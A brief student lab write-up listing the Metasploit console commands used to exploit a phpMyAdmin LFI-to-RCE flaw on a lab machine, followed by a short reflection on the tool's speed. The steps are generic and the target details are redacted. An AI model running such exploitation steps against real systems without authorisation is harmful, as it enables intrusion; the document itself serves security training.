## Running Metasploit
`sudo msfconsole`

## Exploiting Nancurunir

`search <service>`

- `search phpmyadmin`

`use <exploit>`

- `use 6`

 _6 was the LFI RCE exploit which I used manually last scenario_

`set <item> <value>`

- `set USERNAME gandalf`

- `set PASSWORD <password redacted>`

- `set RHOSTS <ip redacted>`

- `set LHOST <ip redacted>`

`exploit`

### Reflection

This lab took something that I somewhat struggled with and made it near-immediate. I felt less like I had "earned" my way into the box, but it was significantly faster, as well as easier to find exploits. Metasploit is a very powerful tool that can be used with ease once you know what to set the values as. 